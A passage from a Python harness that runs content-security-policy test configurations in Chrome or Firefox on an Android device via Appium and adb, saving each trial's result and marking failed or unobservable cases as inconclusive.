            if setting.get('enabled') is False:raise RuntimeError('Firefox refresh disabled; preserved unchanged')
        attempted=0
        for spec in specs:
            cid=spec['configuration_id']
            if cid in existing:continue
            if browser_name=='chrome' and attempted:
                # Reuse the prior completion campaign's per-case attachment lifecycle.
                # Closing a child tab can stale Chrome's native accessibility tree
                # within one UiAutomator session. Do not substitute a WebDriver click.
                d.quit();browser=chrome_session();d=browser.d
                dump(root/('chrome_session_'+uuid.uuid4().hex[:8]+'.json'),dict(capabilities=d.capabilities,configuration_id=cid))
            attempted+=1
            out=root/'trials'/(cid+'__'+uuid.uuid4().hex[:8]);out.mkdir(parents=True)
            print('START '+cid,flush=True)
            try:
                if spec['policy_id'].startswith('M'):
                    d.switch_to.context('NATIVE_APP');r=mobile_case(d,spec,out)
                else:
                    d.switch_to.context(browser.chrome);r=content_case(browser,spec,out,port)
            except Exception as e:
                partial=out/'partial_observation.json'
                if not partial.exists():partial=out/'mobile_baseline.json'
                r=json.loads(partial.read_text()) if partial.exists() else dict(configuration_id=cid,browser=browser_name,exact_csp_header=spec['exact_csp_header'])
                r.update(status='INCONCLUSIVE',reason=str(e),exception=traceback.format_exc())
            dump(out/'result.json',r);report(root)
            print(json.dumps(dict(configuration_id=cid,status=r['status'],reason=r.get('reason'))),flush=True)
            # Batch integrity failures stop immediately. A missing per-policy witness remains inconclusive.
            known_absent_node = 'Need exactly one clickable native' in r.get('reason','') and 'found 0' in r.get('reason','')
            # Diagnosed during smoke: a missing native accessibility node means
            # no tap occurred. Record it as inconclusive, then start an independent
            # preserving session for the next full-batch configuration. Never fall
            # back to guessed coordinates or synthesize an interaction.
            if (r.get('exception') and not (stage=='all' and known_absent_node)) or (stage=='smoke' and r['status']!='PASS'):
                dump(root/('stopped_'+browser_name+'_'+stage+'_'+uuid.uuid4().hex[:8]+'.json'),r);break
    except Exception as e:
        dump(root/('session_error_'+browser_name+'_'+stage+'_'+uuid.uuid4().hex[:8]+'.json'),dict(error=str(e),traceback=traceback.format_exc()))
        print('SESSION ERROR '+str(e),flush=True)
    finally:
        if d:
            try:d.quit()
            except Exception:pass
        if port:
            try:adb('forward','--remove','tcp:'+port)
            except Exception:pass
        report(root)

if __name__=='__main__':
    ap=argparse.ArgumentParser();ap.add_argument('command',choices=['serve','run','report']);ap.add_argument('--root',type=Path,required=True)
    ap.add_argument('--browser',choices=['chrome','firefox'],default='chrome');ap.add_argument('--stage',choices=['smoke','all'],default='smoke');ap.add_argument('--only',nargs='+');args=ap.parse_args()
    if args.command=='serve':serve(args.root.resolve())
    elif args.command=='report':print(json.dumps(report(args.root.resolve()),indent=2))
    else:run(args.root.resolve(),args.browser,args.stage,args.only)
